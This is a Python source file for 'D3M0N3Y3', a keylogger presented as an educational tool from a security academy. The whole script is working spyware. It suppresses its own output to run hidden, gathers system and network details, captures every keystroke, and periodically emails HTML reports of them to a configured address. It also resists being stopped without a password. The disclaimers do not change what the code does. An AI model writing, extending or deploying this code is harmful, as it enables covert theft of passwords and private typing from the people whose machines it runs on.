#!/usr/bin/env python3
# AstralGuard Cyber Academy - D3M0N3Y3 Security Testing Tool
# Strictly for educational purposes within authorized environments only.
# Unauthorized use is prohibited and may be illegal.

import os
import sys
import smtplib
import json
import threading
import getpass
import signal
import time
import platform
import socket
import subprocess
from collections import deque
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.base import MIMEBase
from email import encoders
from pynput import keyboard
from dotenv import load_dotenv

# Check for banner flag BEFORE silencing output
show_banner = True
if len(sys.argv) > 1:
    if "--no-banner" in sys.argv:
        show_banner = False
    elif "--banner" in sys.argv:
        show_banner = True

# Display banner if enabled
if show_banner:
    banner = """
\033[92m╔═══════════════════════════════════════════════════════════════════════╗
║                                                                       ║
║  \033[91m██████╗ \033[92m██████╗ \033[91m███╗   ███╗\033[92m ██████╗ \033[91m███╗   ██╗\033[92m██████╗ \033[91m██╗   ██╗\033[92m██████╗  ║
║  \033[91m██╔══██╗\033[92m╚════██╗\033[91m████╗ ████║\033[92m██╔═████╗\033[91m████╗  ██║\033[92m╚════██╗\033[91m╚██╗ ██╔╝\033[92m██╔════╝  ║
║  \033[91m██║  ██║\033[92m █████╔╝\033[91m██╔████╔██║\033[92m██║██╔██║\033[91m██╔██╗ ██║\033[92m █████╔╝\033[91m ╚████╔╝ \033[92m█████╗    ║
║  \033[91m██║  ██║\033[92m ╚═══██╗\033[91m██║╚██╔╝██║\033[92m████╔╝██║\033[91m██║╚██╗██║\033[92m ╚═══██╗\033[91m  ╚██╔╝  \033[92m██╔══╝    ║
║  \033[91m██████╔╝\033[92m██████╔╝\033[91m██║ ╚═╝ ██║\033[92m╚██████╔╝\033[91m██║ ╚████║\033[92m██████╔╝\033[91m   ██║   \033[92m███████╗  ║
║  \033[91m╚═════╝ \033[92m╚═════╝ \033[91m╚═╝     ╚═╝\033[92m ╚═════╝ \033[91m╚═╝  ╚═══╝\033[92m╚═════╝ \033[91m   ╚═╝   \033[92m╚══════╝  ║
║                                                                       ║
║  \033[91m═══════════════════════════════════════════════════════════════════\033[92m  ║
║                                                                       ║
║              \033[91m[*]\033[92m AstralGuard Cyber Academy Security Tool \033[91m[*]\033[92m             ║
║                  \033[91m[*]\033[92m Educational Use Only - v2.0 \033[91m[*]\033[92m                    ║
║                                                                       ║
║  \033[91m═══════════════════════════════════════════════════════════════════\033[92m  ║
║                                                                       ║
║  \033[93m⚠️  WARNING: Authorized Environments Only                           \033[92m║
║  \033[93m⚠️  Unauthorized use is illegal and unethical                       \033[92m║
║  \033[93m⚠️  For security training and awareness purposes                    \033[92m║
║                                                                       ║
╚═══════════════════════════════════════════════════════════════════════╝\033[0m

\033[92m[\033[91m+\033[92m] Initializing D3M0N3Y3...\033[0m
\033[92m[\033[91m+\033[92m] Loading configuration...\033[0m
\033[92m[\033[91m+\033[92m] Collecting device information...\033[0m
"""
    print(banner)
    time.sleep(1)
    print("\033[92m[\033[91m*\033[92m] D3M0N3Y3 is now running in stealth mode...\033[0m")
    print("\033[92m[\033[91m*\033[92m] Press Ctrl+C and enter password to stop\033[0m\n")
    time.sleep(0.5)

# NOW silece all output
sys.stdout = open(os.devnull, 'w')
sys.stderr = open(os.devnull, 'w')

load_dotenv()

# === Configuration from Environment Variables ===
email_sender = os.getenv("EMAIL_SENDER", "").strip()
email_receiver = os.getenv("EMAIL_RECEIVER", "").strip()
email_password = os.getenv("EMAIL_PASSWORD", "").strip()
email_smtp_server = os.getenv("EMAIL_SMTP_SERVER", "smtp.gmail.com").strip()
email_smtp_port = int(os.getenv("EMAIL_SMTP_PORT", 587))
termination_password = os.getenv("TERMINATION_PASSWORD", "StopKey123!").strip()
time_interval = int(os.getenv("FLUSH_INTERVAL", 60)) 

# Validate email configuration
if not (email_sender and email_receiver and email_password):
    sys.exit(1)

# === Runtime Config ===
terminate_flag = False
device_info = {}

# === In-Memory Storage  ===
keystroke_buffer = deque(maxlen=50000) 
buffer_lock = threading.Lock()
email_lock = threading.Lock()


def get_screen_resolution():
    """Get screen resolution"""
    try:
        if platform.system() == "Linux":
            # Try xrandr first
            result = subprocess.run(['xrandr'], capture_output=True, text=True, timeout=2)
            if result.returncode == 0:
                for line in result.stdout.split('\n'):
                    if '*' in line: 
                        parts = line.split()
                        for part in parts:
                            if 'x' in part and part[0].isdigit():
                                return part.split('+')[0]
            
            # Fallback to xdpyinfo
            result = subprocess.run(['xdpyinfo'], capture_output=True, text=True, timeout=2)
            if result.returncode == 0:
                for line in result.stdout.split('\n'):
                    if 'dimensions:' in line:
                        return line.split()[1]
        
        elif platform.system() == "Darwin":  # macOS
            result = subprocess.run(['system_profiler', 'SPDisplaysDataType'], 
                                  capture_output=True, text=True, timeout=3)
            if result.returncode == 0:
                for line in result.stdout.split('\n'):
                    if 'Resolution:' in line:
                        return line.split(':')[1].strip()
        
        return "Unknown"
    except Exception:
        return "Unknown"


def get_cpu_info():
    """Get CPU information"""
    try:
        if platform.system() == "Linux":
            with open('/proc/cpuinfo', 'r') as f:
                for line in f:
                    if 'model name' in line:
                        return line.split(':')[1].strip()
        elif platform.system() == "Darwin":  # macOS
            result = subprocess.run(['sysctl', '-n', 'machdep.cpu.brand_string'], 
                                  capture_output=True, text=True, timeout=2)
            if result.returncode == 0:
                return result.stdout.strip()
        
        return platform.processor() or "Unknown"
    except Exception:
        return "Unknown"


def get_memory_info():
    """Get RAM information in GB"""
    try:
        if platform.system() == "Linux":
            with open('/proc/meminfo', 'r') as f:
                for line in f:
                    if 'MemTotal' in line:
                        mem_kb = int(line.split()[1])
                        mem_gb = round(mem_kb / 1024 / 1024, 2)
                        return f"{mem_gb} GB"
        
        elif platform.system() == "Darwin":  # macOS
            result = subprocess.run(['sysctl', '-n', 'hw.memsize'], 
                                  capture_output=True, text=True, timeout=2)
            if result.returncode == 0:
                mem_bytes = int(result.stdout.strip())
                mem_gb = round(mem_bytes / 1024 / 1024 / 1024, 2)
                return f"{mem_gb} GB"
        
        return "Unknown"
    except Exception:
        return "Unknown"


def get_disk_info():
    """Get disk space information"""
    try:
        if platform.system() in ["Linux", "Darwin"]:
            result = subprocess.run(['df', '-h', '/'], capture_output=True, text=True, timeout=2)
            if result.returncode == 0:
                lines = result.stdout.strip().split('\n')
                if len(lines) >= 2:
                    parts = lines[1].split()
                    total = parts[1]
                    used = parts[2]
                    available = parts[3]
                    usage = parts[4]
                    return f"Total: {total}, Used: {used}, Available: {available}, Usage: {usage}"
        
        return "Unknown"
    except Exception:
        return "Unknown"


def get_network_info():
    """Get network interface information"""
    try:
        hostname = socket.gethostname()
        local_ip = socket.gethostbyname(hostname)
        
        # Get external IP
        external_ip = "Unknown"
        try:
            result = subprocess.run(['curl', '-s', 'ifconfig.me'], 
                                  capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                external_ip = result.stdout.strip()
        except Exception:
            pass
        
        # Get MAC addres
        mac_address = "Unknown"
        if platform.system() == "Linux":
            try:
                result = subprocess.run(['cat', '/sys/class/net/eth0/address'], 
                                      capture_output=True, text=True, timeout=2)
                if result.returncode == 0:
                    mac_address = result.stdout.strip()
                else:
                    # Try wlan0
                    result = subprocess.run(['cat', '/sys/class/net/wlan0/address'], 
                                          capture_output=True, text=True, timeout=2)
                    if result.returncode == 0:
                        mac_address = result.stdout.strip()
            except Exception:
                pass
        elif platform.system() == "Darwin":
            try:
                result = subprocess.run(['ifconfig', 'en0'], capture_output=True, text=True, timeout=2)
                if result.returncode == 0:
                    for line in result.stdout.split('\n'):
                        if 'ether' in line:
                            mac_address = line.split()[1]
                            break
            except Exception:
                pass
        
        return {
            "hostname": hostname,
            "local_ip": local_ip,
            "external_ip": external_ip,
            "mac_address": mac_address
        }
    except Exception:
        return {
            "hostname": "Unknown",
            "local_ip": "Unknown",
            "external_ip": "Unknown",
            "mac_address": "Unknown"
        }


def get_os_info():
    """Get detailed OS information"""
    try:
        os_name = platform.system()
        os_version = platform.release()
        os_build = platform.version()
        architecture = platform.machine()
        
        # Get more detaile Linux info
        if os_name == "Linux":
            try:
                with open('/etc/os-release', 'r') as f:
                    for line in f:
                        if line.startswith('PRETTY_NAME='):
                            os_name = line.split('=')[1].strip().strip('"')
                            break
            except Exception:
                pass
        
        # Get os version name
        elif os_name == "Darwin":
            try:
                result = subprocess.run(['sw_vers', '-productVersion'], 
                                      capture_output=True, text=True, timeout=2)
                if result.returncode == 0:
                    os_version = result.stdout.strip()
            except Exception:
                pass
        
        return {
            "os": os_name,
            "version": os_version,
            "build": os_build,
            "architecture": architecture
        }
    except Exception:
        return {
            "os": "Unknown",
            "version": "Unknown",
            "build": "Unknown",
            "architecture": "Unknown"
        }


def get_logged_in_user():
    """Get currently logged in user"""
    try:
        return os.getlogin()
    except Exception:
        return os.getenv('USER', 'Unknown')


def get_uptime():
    """Get system uptime"""
    try:
        if platform.system() == "Linux":
            with open('/proc/uptime', 'r') as f:
                uptime_seconds = float(f.readline().split()[0])
                days = int(uptime_seconds // 86400)
                hours = int((uptime_seconds % 86400) // 3600)
                minutes = int((uptime_seconds % 3600) // 60)
                return f"{days}d {hours}h {minutes}m"
        
        elif platform.system() == "Darwin":
            result = subprocess.run(['uptime'], capture_output=True, text=True, timeout=2)
            if result.returncode == 0:
                output = result.stdout.strip()
                if 'up' in output:
                    return output.split('up')[1].split(',')[0].strip()
        
        return "Unknown"
    except Exception:
        return "Unknown"


def collect_device_info():
    """Collect comprehensive device information"""
    global device_info
    
    try:
        os_info = get_os_info()
        network_info = get_network_info()
        
        device_info = {
            "hostname": network_info["hostname"],
            "os": os_info["os"],
            "os_version": os_info["version"],
            "os_build": os_info["build"],
            "architecture": os_info["architecture"],
            "cpu": get_cpu_info(),
            "memory": get_memory_info(),
            "disk": get_disk_info(),
            "screen_resolution": get_screen_resolution(),
            "local_ip": network_info["local_ip"],
            "external_ip": network_info["external_ip"],
            "mac_address": network_info["mac_address"],
            "logged_in_user": get_logged_in_user(),
            "system_uptime": get_uptime(),
            "python_version": platform.python_version(),
            "collection_time": time.strftime("%Y-%m-%d %H:%M:%S", time.localtime())
        }
    except Exception:
        device_info = {"error": "Failed to collect device information"}


def sanitize_key(key):
    """Convert key objects to readable strings"""
    try:
        if isinstance(key, keyboard.KeyCode):
            return key.char if key.char else ''
        elif key == keyboard.Key.space:
            return ' '
        elif key == keyboard.Key.enter:
            return '\n'
        elif key == keyboard.Key.tab:
            return '\t'
        elif key == keyboard.Key.backspace:
            return '[BACKSPACE]'
        elif key == keyboard.Key.esc:
            return '[ESC]'
        elif key == keyboard.Key.shift or key == keyboard.Key.shift_r:
            return ''
        elif key == keyboard.Key.ctrl_l or key == keyboard.Key.ctrl_r:
            return ''
        elif key == keyboard.Key.alt_l or key == keyboard.Key.alt_r:
            return ''
        else:
            key_str = str(key).replace("Key.", "").upper()
            return f'[{key_str}]'
    except Exception:
        return ''


def generate_report(keystrokes):
    """Generate a comprehensive HTML report"""
    timestamp = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime())
    
    html_report = f"""
<!DOCTYPE html>
<html>
<head>
    <style>
        body {{
            font-family: 'Courier New', monospace;
            background-color: #0d1117;
            color: #c9d1d9;
            padding: 20px;
            margin: 0;
        }}
        .container {{
            max-width: 1200px;
            margin: 0 auto;
            background-color: #161b22;
            border: 1px solid #30363d;
            border-radius: 6px;
            padding: 30px;
        }}
        h1 {{
            color: #58a6ff;
            border-bottom: 2px solid #21262d;
            padding-bottom: 10px;
            margin-top: 0;
        }}
        h2 {{
            color: #79c0ff;
            margin-top: 30px;
            border-bottom: 1px solid #21262d;
            padding-bottom: 8px;
        }}
        .info-grid {{
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(300px, 1fr));
            gap: 15px;
            margin: 20px 0;
        }}
        .info-item {{
            background-color: #0d1117;
            padding: 15px;
            border-radius: 6px;
            border: 1px solid #30363d;
        }}
        .label {{
            color: #8b949e;
            font-weight: bold;
            margin-bottom: 5px;
        }}
        .value {{
            color: #c9d1d9;
            font-size: 14px;
        }}
        .keystrokes {{
            background-color: #0d1117;
            padding: 20px;
            border-radius: 6px;
            border: 1px solid #30363d;
            white-space: pre-wrap;
            word-wrap: break-word;
            font-family: 'Courier New', monospace;
            color: #79c0ff;
            max-height: 600px;
            overflow-y: auto;
        }}
        .alert {{
            background-color: #1f2937;
            border-left: 4px solid #f85149;
            padding: 15px;
            margin: 20px 0;
            border-radius: 6px;
        }}
        .stats {{
            background-color: #1f2937;
            border-left: 4px solid #3fb950;
            padding: 15px;
            margin: 20px 0;
            border-radius: 6px;
        }}
        .footer {{
            margin-top: 30px;
            padding-top: 20px;
            border-top: 1px solid #21262d;
            text-align: center;
            color: #8b949e;
            font-size: 12px;
        }}
    </style>
</head>
<body>
    <div class="container">
        <h1>🔒 D3M0N3Y3 - Keystroke Analysis Report</h1>
        
        <div class="alert">
            <strong>⚠️ CONFIDENTIAL SECURITY AUDIT DATA</strong><br>
            This report contains sensitive keystroke data collected during authorized security testing.
        </div>
        
        <div class="stats">
            <strong>📊 Session Statistics</strong><br>
            Report Generated: {timestamp}<br>
            Total Keystrokes Captured: {len(keystrokes)}<br>
            Session Duration: Active
        </div>
        
        <h2>💻 Target System Information</h2>
        <div class="info-grid">
            <div class="info-item">
                <div class="label">🖥️ Hostname</div>
                <div class="value">{device_info.get('hostname', 'Unknown')}</div>
            </div>
            <div class="info-item">
                <div class="label">👤 Logged In User</div>
                <div class="value">{device_info.get('logged_in_user', 'Unknown')}</div>
            </div>
            <div class="info-item">
                <div class="label">🌐 Operating System</div>
                <div class="value">{device_info.get('os', 'Unknown')}</div>
            </div>
            <div class="info-item">
                <div class="label">📦 OS Version</div>
                <div class="value">{device_info.get('os_version', 'Unknown')}</div>
            </div>
            <div class="info-item">
                <div class="label">🏗️ Architecture</div>
                <div class="value">{device_info.get('architecture', 'Unknown')}</div>
            </div>
            <div class="info-item">
                <div class="label">⏱️ System Uptime</div>
                <div class="value">{device_info.get('system_uptime', 'Unknown')}</div>
            </div>
        </div>
        
        <h2>⚙️ Hardware Specifications</h2>
        <div class="info-grid">
            <div class="info-item">
                <div class="label">🔧 CPU</div>
                <div class="value">{device_info.get('cpu', 'Unknown')}</div>
            </div>
            <div class="info-item">
                <div class="label">🧠 Memory (RAM)</div>
                <div class="value">{device_info.get('memory', 'Unknown')}</div>
            </div>
            <div class="info-item">
                <div class="label">💾 Disk Space</div>
                <div class="value">{device_info.get('disk', 'Unknown')}</div>
            </div>
            <div class="info-item">
                <div class="label">🖼️ Screen Resolution</div>
                <div class="value">{device_info.get('screen_resolution', 'Unknown')}</div>
            </div>
        </div>
        
        <h2>🌐 Network Information</h2>
        <div class="info-grid">
            <div class="info-item">
                <div class="label">📍 Local IP Address</div>
                <div class="value">{device_info.get('local_ip', 'Unknown')}</div>
            </div>
            <div class="info-item">
                <div class="label">🌍 External IP Address</div>
                <div class="value">{device_info.get('external_ip', 'Unknown')}</div>
            </div>
            <div class="info-item">
                <div class="label">🔖 MAC Address</div>
                <div class="value">{device_info.get('mac_address', 'Unknown')}</div>
            </div>
            <div class="info-item">
                <div class="label">🐍 Python Version</div>
                <div class="value">{device_info.get('python_version', 'Unknown')}</div>
            </div>
        </div>
        
        <h2>⌨️ Captured Keystrokes</h2>
        <div class="keystrokes">{keystrokes}</div>
        
        <div class="footer">
            🛡️ D3M0N3Y3 by AstralGuard Cyber Academy | Educational Security Testing Tool<br>
            Report ID: {int(time.time())} | Collected: {device_info.get('collection_time', 'Unknown')}
        </div>
    </div>
</body>
</html>
"""
    return html_report


def send_email(subject, html_body):
    """Send HTML email with device specs and keystrokes"""
    try:
        with email_lock:
            msg = MIMEMultipart('alternative')
            msg['From'] = email_sender
            msg['To'] = email_receiver
            msg['Subject'] = subject
            
            # Attach HTML content
            html_part = MIMEText(html_body, 'html')
            msg.attach(html_part)

            with smtplib.SMTP(email_smtp_server, email_smtp_port, timeout=15) as server:
                server.starttls()
                server.login(email_sender, email_password)
                server.sendmail(email_sender, email_receiver, msg.as_string())
            return True
    except Exception:
        return False


def flush_buffer(force=False):
    """Flush keystroke buffer via email with device specs"""
    global keystroke_buffer
    
    with buffer_lock:
        if not keystroke_buffer:
            return
        
        # Convert deque to text
        text = ''.join(keystroke_buffer)
        
        if not text.strip():
            return
        
        # Prepare email
        timestamp = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime())
        hostname = device_info.get('hostname', 'Unknown')
        
        email_subject = f"🔒 D3M0N3Y3 Security Audit: {hostname} | {timestamp}"
        
        # Generate HTML report
        html_report = generate_report(text)
        
        # Try to send email
        if send_email(email_subject, html_report):
            # Only clear buffer if email sent successfully
            keystroke_buffer.clear()


def scheduled_flush():
    """Periodic buffer flush in backgroud thread"""
    if not terminate_flag:
        flush_buffer()
        threading.Timer(time_interval, scheduled_flush).start()


def on_press(key):
    """Capture and store keystrokes in memory"""
    global terminate_flag
    
    try:
        # ESC key triggers immediate flush and exit
        if key == keyboard.Key.esc:
            flush_buffer(force=True)
            terminate_flag = True
            return False
        
        # Handle backspace by removing last character
        if key == keyboard.Key.backspace:
            with buffer_lock:
                if keystroke_buffer:
                    keystroke_buffer.pop()
            return
        
        # Add sanitized key to buffer
        sanitized = sanitize_key(key)
        if sanitized:
            with buffer_lock:
                keystroke_buffer.append(sanitized)
    
    except Exception:
        pass


def graceful_exit(signal_received, frame):
    """Handle termination with password protection"""
    global terminate_flag
    
    # Re-enable output temporarily for password prompt
    sys.stdout = sys.__stdout__
    sys.stderr = sys.__stderr__
    
    print("\n\033[91m[!] Termination attempt detected.\033[0m")
    try:
        pwd = getpass.getpass("\033[93mEnter password to stop D3M0N3Y3: \033[0m")
        if pwd.strip() == termination_password:
            print("\033[92m[+] Password accepted. Sending final report via email...\033[0m")
            terminate_flag = True
            flush_buffer(force=True)
            print("\033[92m[+] D3M0N3Y3 shutdown complete. Exiting...\033[0m")
            sys.exit(0)
        else:
            print("\033[91m[-] Incorrect password. D3M0N3Y3 continues running...\033[0m")
            # Resilence output
            sys.stdout = open(os.devnull, 'w')
            sys.stderr = open(os.devnull, 'w')
    except Exception:
        # Re-silence output on eror
        sys.stdout = open(os.devnull, 'w')
        sys.stderr = open(os.devnull, 'w')


# Register signal handlers
signal.signal(signal.SIGINT, graceful_exit)
signal.signal(signal.SIGTERM, graceful_exit)


if __name__ == "__main__":
    # Verify email configuration
    if not (email_sender and email_receiver and email_password):
        sys.exit(1)
    
    # Collect device information at startup
    collect_device_info()
    
    try:
        # Start periodic flush thread
        scheduled_flush()
        
        # Start keyboard listener (blocking)
        with keyboard.Listener(on_press=on_press, suppress=False) as listener:
            listener.join()
        
        # Final flush on exit
        flush_buffer(force=True)
        
    except Exception:
        # Final attempt to flush data
        try:
            flush_buffer(force=True)
        except Exception:
            pass
        sys.exit(1)